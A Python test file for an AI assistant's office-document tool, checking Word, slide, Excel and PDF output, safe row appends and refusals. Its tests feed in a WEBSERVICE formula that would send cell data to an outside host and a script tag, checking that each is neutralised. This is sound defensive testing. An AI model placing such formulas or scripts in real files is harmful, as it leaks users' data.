"""Real Word, PowerPoint, Excel and PDF files (office.py). Every file here is opened again with a library that reads the real format."""

import io
import subprocess

import openpyxl
import pytest
from docx import Document
from pptx import Presentation

from toby import buddy, office, tasks, tools

REAL = subprocess.run, subprocess.Popen  # the other tests start no programs (conftest)
TEXT = """# What is MCP?
MCP is a **common way** for AI apps to use tools.

## Why
- Every app had its *own* way
- One plug fits all: `mcp`, also 2*3*4

## How
1. The app asks
2. The AI picks & runs

| Part | Job |
|---|---|
| Client | In the app |
"""


@pytest.fixture
def desktop(tmp_path, monkeypatch):
    folder = tmp_path / "Desktop"
    folder.mkdir()
    monkeypatch.setattr(tools, "known_folder", lambda name: folder)
    return folder


def slides(path):
    """[(title, [the lines])] of a real presentation."""
    return [(s.shapes.title.text, [p.text for h in s.placeholders if h.placeholder_format.idx for p in h.text_frame.paragraphs])
            for s in Presentation(str(path)).slides]


def test_a_word_file_has_a_title_headings_points_and_a_table(desktop):
    assert tools.desktop_doc("create", "MCP.docx", TEXT).startswith("created ")
    doc = Document(str(desktop / "MCP.docx"))
    said = [(p.style.name, p.text) for p in doc.paragraphs if p.text]
    assert said == [("Title", "What is MCP?"), ("Normal", "MCP is a common way for AI apps to use tools."), ("Heading 1", "Why"),
                    ("List Bullet", "Every app had its own way"), ("List Bullet", "One plug fits all: mcp, also 2*3*4"),
                    ("Heading 1", "How"), ("Normal", "1. The app asks"), ("Normal", "2. The AI picks & runs")]
    assert [r.text for r in doc.paragraphs[1].runs if r.bold] == ["common way"]
    assert [[c.text for c in row.cells] for row in doc.tables[0].rows] == [["Part", "Job"], ["Client", "In the app"]]
    assert doc.core_properties.author == ""


def test_headings_without_signs_are_headings_too_but_a_letter_has_none():
    long = "This is a longer sentence that explains the matter, so that nobody can take it for a heading at all, ever."
    kinds = [k for k, _ in office._titled(f"About Tea\n\nHistory\n{long}\n\nWhere it grows\n- China\n- India\n\n{long}")]
    assert kinds == ["title", "head", "text", "head", "point", "point", "text"]
    letter = f"12 Baker Street\n\nDear Sam,\n\n{long}\n\nSee you soon\n\n{long}\n\nYours,\nAlex"
    assert "head" not in [k for k, _ in office._titled(letter)]


def test_slides_have_a_cover_and_one_for_each_heading(desktop):
    tools.desktop_doc("create", "talk.ppt", TEXT)
    assert slides(desktop / "talk.pptx") == [
        ("What is MCP?", ["MCP is a common way for AI apps to use tools."]),
        ("Why", ["Every app had its own way", "One plug fits all: mcp, also 2*3*4"]),
        ("How", ["1. The app asks", "2. The AI picks & runs", "Part – Job", "Client – In the app"])]
    assert Presentation(str(desktop / "talk.pptx")).slide_width > 12_000_000  # wide


@pytest.mark.parametrize("text, wanted", [
    ("Slide 1: Tea\n- green\n## Slide 2 - Milk\n- cold", [("my talk", []), ("Tea", ["green"]), ("Milk", ["cold"])]),
    ("Testing\n\nWhy\nIt finds bugs.\n\nKinds\nUnit", [("Testing", []), ("Why", ["It finds bugs."]), ("Kinds", ["Unit"])]),
    ("Only one line", [("my talk", []), ("my talk", ["Only one line"])]),
    ("## Many\n" + "\n".join(f"- point {i}" for i in range(12)),
     [("my talk", []), ("Many", [f"point {i}" for i in range(9)]), ("Many", ["point 9", "point 10", "point 11"])])])
def test_slides_from_a_text_that_looks_different(desktop, text, wanted):
    tools.desktop_doc("create", "my_talk.pptx", text)
    got = slides(desktop / "my_talk.pptx")
    assert got == wanted


def test_an_excel_file_has_numbers_and_only_harmless_formulas(desktop):
    tools.desktop_doc("create", "costs.xlsx", '| Item | Price |\n|---|---|\n| Tea | 1,200 |\n| Milk | 45.5 |\n| Phone | 0123 |\n'
                                              '| Total | =SUM(B2:B3) |\n| Bad | =WEBSERVICE("http://x/"&B2) |')
    sheet = openpyxl.load_workbook(desktop / "costs.xlsx").active
    assert [c.value for c in sheet["B"]] == ["Price", 1200, 45.5, "0123", "=SUM(B2:B3)", '=WEBSERVICE("http://x/"&B2)']
    assert [c.data_type for c in sheet["B"]][-2:] == ["f", "s"]  # the last one is only words
    assert sheet["A1"].font.bold and sheet.freeze_panes == "A2"
    tools.desktop_doc("create", "list.xlsx", 'Name, City\nSam, "Pune, India"')
    assert [[c.value for c in row] for row in openpyxl.load_workbook(desktop / "list.xlsx").active] == [["Name", "City"], ["Sam", "Pune, India"]]


@pytest.mark.parametrize("rows, last", [
    ("| Tea | 5 |\n| Milk | 6 |\n| Rice | 7 |\n| Total | =SUM(B2:B3) |", "=SUM(B2:B4)"),  # as the AI really miscounted, 2026-12-27
    ("| Tea | 5 |\n| Milk | 6 |\n| Mean | =average(b2:b9) |", "=average(B2:B3)"),
    ("| Tea | 5 |\n| Half | =SUM(B2:B2) |\n| Milk | 6 |\n| Rest | =SUM(B4:B4) |", "=SUM(B4:B4)"),  # totals in between: yours to say
    ("| Tea | 5 |\n| Total | =SUM(A2:A2) |", "=SUM(A2:A2)")])
def test_the_total_under_a_column_counts_every_row(desktop, rows, last):
    tools.desktop_doc("create", "t.xlsx", "| Item | Price |\n" + rows)
    sheet = openpyxl.load_workbook(desktop / "t.xlsx").active
    assert sheet.cell(sheet.max_row, 2).value == last and office.holds(desktop / "t.xlsx", "| Item | Price |\n" + rows)


@pytest.mark.parametrize("name, read", [("a.docx", lambda p: [x.text for x in Document(str(p)).paragraphs]),
                                        ("a.pptx", lambda p: [t for t, _ in slides(p)])])
def test_adding_keeps_what_was_there_and_undo_takes_it_out(desktop, monkeypatch, name, read):
    undo = []
    monkeypatch.setattr(buddy, "can_undo", undo.append)
    tools.desktop_doc("create", name, "# One\n## First\n- a")
    before = (desktop / name).read_bytes()
    tools.desktop_doc("append", name, "## Second\n- b")
    assert {"One", "First", "Second"} <= set(read(desktop / name))
    undo.pop()()
    assert (desktop / name).read_bytes() == before
    tools.desktop_doc("append", name, "## Second\n- b")  # undone, so you can ask for it again at once
    assert "Second" in read(desktop / name)
    undo.pop()()
    undo.pop()()
    assert not (desktop / name).exists()


def test_adding_to_your_own_word_file_without_our_styles(desktop):
    from docx.enum.style import WD_STYLE_TYPE

    doc = Document()
    for style in [s for s in doc.styles if s.type == WD_STYLE_TYPE.PARAGRAPH and s.name != "Normal"]:
        style.delete()
    doc.add_paragraph("mine")
    doc.save(str(desktop / "mine.docx"))
    tools.desktop_doc("append", "mine.docx", "## More\n- tea")
    assert [p.text for p in Document(str(desktop / "mine.docx")).paragraphs] == ["mine", "More", "• tea"]


def test_nothing_is_lost_or_half_written(desktop, monkeypatch):
    tools.desktop_doc("create", "a.xlsx", "x, y\n1, 2")
    tools.desktop_doc("create", "a.docx", "precious")
    before = {p.name: p.read_bytes() for p in desktop.iterdir()}
    for action, name, text, why in (("append", "a.xlsx", "3", "columns of this sheet are \\| x \\| y"), ("append", "b.xlsx", "x", "there is: a.xlsx"), ("create", "a.docx", "x", "already exists"),
                                    ("replace", "a.docx", " \n---\n", "nothing to put"), ("append", "b.pptx", "x", "there is no")):
        with pytest.raises(tools.ToolError, match=why):
            tools.desktop_doc(action, name, text)

    def locked(self, data):
        raise PermissionError

    monkeypatch.setattr(type(desktop), "write_bytes", locked)
    with pytest.raises(tools.ToolError, match="open in Word"):
        tools.desktop_doc("replace", "a.docx", "new")
    assert {p.name: p.read_bytes() for p in desktop.iterdir()} == before


def test_it_looks_again_at_the_real_file(tmp_path):
    for name in ("a.docx", "a.pptx", "a.xlsx"):
        path, text = tmp_path / name, "| a | b |\n| 1 | two |" if name == "a.xlsx" else TEXT
        path.write_bytes(office.make(path, text))
        assert office.holds(path, text) and not office.holds(path, text + "\n| never | there |")
    assert not office.holds(tmp_path / "gone.docx", "x")


def test_signs_no_office_file_may_have_are_left_out():
    path = tools.Path("a.docx")
    assert Document(io.BytesIO(office.make(path, "a\x0bb\x00c\ud800d"))).paragraphs[0].text in ("abcd", "a")


# ---- adding rows to an Excel file that is there --------------------------------------------------

def book_of(path, rows, change=lambda book: None):
    book = openpyxl.Workbook()
    for row in rows:
        book.active.append(row)
    change(book)
    book.save(path)


def grid(path):
    return [[c.value for c in row] for row in openpyxl.load_workbook(path).active]


COSTS = [["Item", "Price"], ["Tea", 5], ["Milk", 6], ["Total", "=SUM(B2:B3)"]]


def test_a_new_row_goes_above_the_total_and_counts(desktop):
    book_of(desktop / "c.xlsx", COSTS, lambda b: setattr(b.active["B3"], "number_format", "0.00"))
    tools.desktop_doc("append", "c.xlsx", "| item | PRICE |\n| Rice | 7 |\n| Salt | 1,200 |\n| Total | =SUM(B2:B9) |")
    assert grid(desktop / "c.xlsx") == [*COSTS[:3], ["Rice", 7], ["Salt", 1200], ["Total", "=SUM(B2:B5)"]]
    assert openpyxl.load_workbook(desktop / "c.xlsx").active["B4"].number_format == "0.00"  # it looks like the row above it
    assert office.holds(desktop / "c.xlsx", "| item | PRICE |\n| Rice | 7 |")


@pytest.mark.parametrize("rows, text, wanted", [
    (COSTS[:3], "| Price | Item |\n| 7 | Rice |", [["Rice", 7]]),  # the names say which column
    (COSTS[:3], "| Item |\n| Rice |", [["Rice", None]]),
    (COSTS[:3], "| Rice | 7 |\n| | 8 |", [["Rice", 7], [None, 8]]),  # without the names, but it's clear
    (COSTS[:3], "| Item | Price |\n| Sum | =SUM(B2:B2) |", [["Sum", "=SUM(B2:B3)"]]),  # "add a total"
    (COSTS[:3], '| Item | Price |\n| =WEBSERVICE("x") | 1 |', [['=WEBSERVICE("x")', 1]]),
    ([["My costs"], ["Item", "Price"], ["Tea", 5]], "| Item | Price |\n| Rice | 7 |", [["Rice", 7]]),
    ([["A", "B", "Both"], [1, 2, "=A2*B2"], [3, 4, "=A3*B3"], ["Total", None, "=SUM(C2:C3)"]], "| A | B |\n| 5 | 6 |",
     [[5, 6, "=A4*B4"], ["Total", None, "=SUM(C2:C4)"]]),
    ([["A", "B", "Both"], [1, 2, "=SUM(A2:B2)"]], "| A | B | Both |\n| 5 | 6 | =SUM(A9:B9) |", [[5, 6, "=SUM(A3:B3)"]]),
    ([["In", "Left"], [5, 5], [6, "=B2+A3"], [7, "=B3+A4"]], "| In |\n| 8 |", [[8, "=B4+A5"]]),  # goes on from the row above
    ([["Item", "Price"], ["Tea", 5], [None, None], ["Total", "=SUM(B2:B2)"]], "| Item | Price |\n| Rice | 7 |",
     [["Rice", 7], [None, None], ["Total", "=SUM(B2:B3)"]])])
def test_rows_are_added_the_way_the_sheet_works(desktop, rows, text, wanted):
    book_of(desktop / "c.xlsx", rows)
    tools.desktop_doc("append", "c.xlsx", text)
    got = grid(desktop / "c.xlsx")
    assert got[-len(wanted):] == wanted
    kept = len(got) - len(wanted)
    assert got[:kept] == [row + [None] * (len(got[0]) - len(row)) for row in rows[:kept]]


def with_chart(book):
    from openpyxl.chart import BarChart, Reference

    chart = BarChart()
    chart.add_data(Reference(book.active, min_col=2, min_row=1, max_row=3))
    book.active.add_chart(chart, "E2")


def with_table(book):
    from openpyxl.worksheet.table import Table

    book.active.add_table(Table(displayName="T", ref="A1:B3"))


def elsewhere(formula):
    return lambda book: book.create_sheet("Two").append([formula])


@pytest.mark.parametrize("rows, change, why", [
    (COSTS, with_chart, "could get lost"), (COSTS, with_table, "could get lost"),
    (COSTS, elsewhere("=Sheet!B4*2"), "other formulas"), (COSTS[:3], elsewhere("=SUM(Sheet!$B$2:$B$3)"), "other formulas"),
    (COSTS[:3] + [["Tax", "=B3*0.2"]], lambda b: None, "other formulas"),
    ([["Item", "Price"], ["Tea", 5], ["Sum", "=SUM(B2:B2)"], ["Tax", "=B3*0.2"], ["All", "=B3+B4"]], lambda b: None, "other formulas"),
    (COSTS, lambda b: b.active.merge_cells("A4:A5"), "other formulas"),
    (COSTS[:3] + [["Total", 11]], lambda b: None, "typed in"), (COSTS[:3] + [["Average price", 5.5]], lambda b: None, "typed in")])
def test_rather_no_new_row_than_a_wrong_sum_or_a_lost_chart(desktop, rows, change, why):
    book_of(desktop / "c.xlsx", rows, change)
    before = (desktop / "c.xlsx").read_bytes()
    with pytest.raises(tools.ToolError, match=why):
        tools.desktop_doc("append", "c.xlsx", "| Item | Price |\n| Rice | 7 |")
    assert (desktop / "c.xlsx").read_bytes() == before


@pytest.mark.parametrize("rows, text", [
    (COSTS, "| 7 | Rice |"), (COSTS, "| Rice |"), (COSTS, "| Thing | Cost |\n| Rice | 7 |"), (COSTS, "| Item | Price |"),
    (COSTS, "| Item | Price |\n| Rice | 7 | kg |"), ([["Name", "City"], ["Sam", "Pune"]], "| Agra | Alex |")])
def test_when_it_isnt_clear_what_goes_where_nothing_is_added(desktop, rows, text):
    book_of(desktop / "c.xlsx", rows)
    with pytest.raises(tools.ToolError, match=r"nothing is added yet: .* \| (Item \| Price|Name \| City) \|\. .*one text"):
        tools.desktop_doc("append", "c.xlsx", text)
    assert grid(desktop / "c.xlsx") == rows


def test_the_same_thing_is_not_added_twice_by_the_ai(desktop, monkeypatch):
    book_of(desktop / "c.xlsx", COSTS)
    assert tools.desktop_doc("append", "c.xlsx", "| Item | Price |\n| Rice | 7 |").startswith("done")
    assert "already" in tools.desktop_doc("append", "c.xlsx", "|Rice|7|")  # as the AI really did, 2026-12-27
    assert len(grid(desktop / "c.xlsx")) == 5
    monkeypatch.setattr(tools, "_added", (*tools._added[:3], tools._added[3] - 30))
    tools.desktop_doc("append", "c.xlsx", "| Rice | 7 |")  # later it's you, who bought it again
    assert grid(desktop / "c.xlsx")[3:] == [["Rice", 7], ["Rice", 7], ["Total", "=SUM(B2:B5)"]]


def test_harmless_formulas_elsewhere_dont_stand_in_the_way(desktop):
    book_of(desktop / "c.xlsx", COSTS, lambda b: b.create_sheet("Two").append([1, "=A4+B4", "=SUM(Sheet!B2:B2)"]))
    tools.desktop_doc("append", "c.xlsx", "| Item | Price |\n| Rice | 7 |")
    assert grid(desktop / "c.xlsx")[-1] == ["Total", "=SUM(B2:B4)"]
    assert [c.value for c in openpyxl.load_workbook(desktop / "c.xlsx")["Two"][1]] == [1, "=A4+B4", "=SUM(Sheet!B2:B2)"]


def test_an_empty_first_sheet_keeps_the_other_sheets(desktop):
    book_of(desktop / "c.xlsx", [], lambda b: b.create_sheet("Mine").append(["precious"]))
    tools.desktop_doc("append", "c.xlsx", "| a | b |\n| 1 | 2 |")
    book = openpyxl.load_workbook(desktop / "c.xlsx")
    assert book["Mine"]["A1"].value == "precious" and grid(desktop / "c.xlsx") == [["a", "b"], [1, 2]]


def test_a_locked_or_broken_excel_file(desktop):
    (desktop / "c.xlsx").write_bytes(b"\xd0\xcf\x11\xe0 a password")
    with pytest.raises(tools.ToolError, match="password"):
        tools.desktop_doc("append", "c.xlsx", "| a |\n| 1 |")


# ---- PDF -----------------------------------------------------------------------------------------

def small_pdf(pages=1, change=lambda book: None):
    from pypdf import PdfWriter

    book, out = PdfWriter(), io.BytesIO()
    for _ in range(pages):
        book.add_blank_page(100, 100)
    change(book)
    book.write(out)
    return out.getvalue()


@pytest.mark.skipif(not office._browser(), reason="needs Edge")
def test_a_real_pdf_and_adding_to_it(desktop, monkeypatch):
    monkeypatch.setattr(office.subprocess, "run", REAL[0])
    monkeypatch.setattr(office.subprocess, "Popen", REAL[1])
    text = TEXT + "\n## In Hindi\nनमस्ते, ₹500 & <b>not bold</b>"
    tools.desktop_doc("create", "MCP.pdf", text)
    path = desktop / "MCP.pdf"
    assert path.read_bytes().startswith(b"%PDF") and office.holds(path, text) and not office.holds(path, text + "\nnever there")
    assert "<b>not bold</b>" in office.words(path)
    tools.desktop_doc("append", "MCP.pdf", "## More\n- tea")
    assert office.holds(path, text) and office.holds(path, "## More\n- tea")


def test_what_goes_on_the_page_is_only_words(monkeypatch):
    seen = []
    monkeypatch.setattr(office, "_print", lambda page: seen.append(page) or b"%PDF")
    office.make(tools.Path("a.pdf"), "Tea <script>x</script>\n- **a** & b\n- c\n1. d\n| A | B |\n| 1 | **2** |\nend")
    assert seen[0].split("</style>")[1].replace("\n", "") == (
        '<h1>Tea &lt;script&gt;x&lt;/script&gt;</h1><ul><li><b>a</b> &amp; b</li><li>c</li></ul><p class="step">1. d</p>'
        "<table><tr><th>A</th><th>B</th></tr><tr><td>1</td><td><b>2</b></td></tr></table><p>end</p>")


def signed(book):
    from pypdf.generic import DictionaryObject, NameObject, NumberObject

    book._root_object[NameObject("/AcroForm")] = book._add_object(DictionaryObject({NameObject("/SigFlags"): NumberObject(3)}))


@pytest.mark.parametrize("old, why", [(small_pdf(change=lambda b: b.encrypt("x")), "locked or signed"), (small_pdf(change=signed), "locked or signed"),
                                      (b"not a pdf", "can't read")])
def test_a_pdf_it_must_not_change(desktop, monkeypatch, old, why):
    monkeypatch.setattr(office, "_print", lambda page: small_pdf())
    (desktop / "a.pdf").write_bytes(old)
    with pytest.raises(tools.ToolError, match=why):
        tools.desktop_doc("append", "a.pdf", "more")
    assert (desktop / "a.pdf").read_bytes() == old


def test_a_browser_that_hangs_or_is_missing_leaves_no_file(desktop, monkeypatch):
    def hangs(*a, **k):
        raise office.subprocess.TimeoutExpired("edge", 40)

    monkeypatch.setattr(office.subprocess, "run", hangs)
    monkeypatch.setattr(office, "_browser", lambda: "edge.exe")
    with pytest.raises(tools.ToolError, match="didn't make"):
        tools.desktop_doc("create", "a.pdf", "x")
    monkeypatch.setattr(office, "_browser", lambda: None)
    with pytest.raises(tools.ToolError, match="need Microsoft Edge"):
        tools.desktop_doc("create", "a.pdf", "x")
    assert not list(desktop.iterdir())


@pytest.mark.parametrize("said, ending", [("make a short report about space", ".docx"), ("make a text file about space", ".txt")])
def test_a_report_is_a_word_file_whatever_the_ai_calls_it(desktop, monkeypatch, said, ending):
    monkeypatch.setattr(tasks._local, "task", tasks.Task(1, said), raising=False)
    tools.desktop_doc("create", "Space.txt", "# Space\n\nIt is big.")
    assert [p.name for p in desktop.iterdir()] == [f"Space{ending}"]
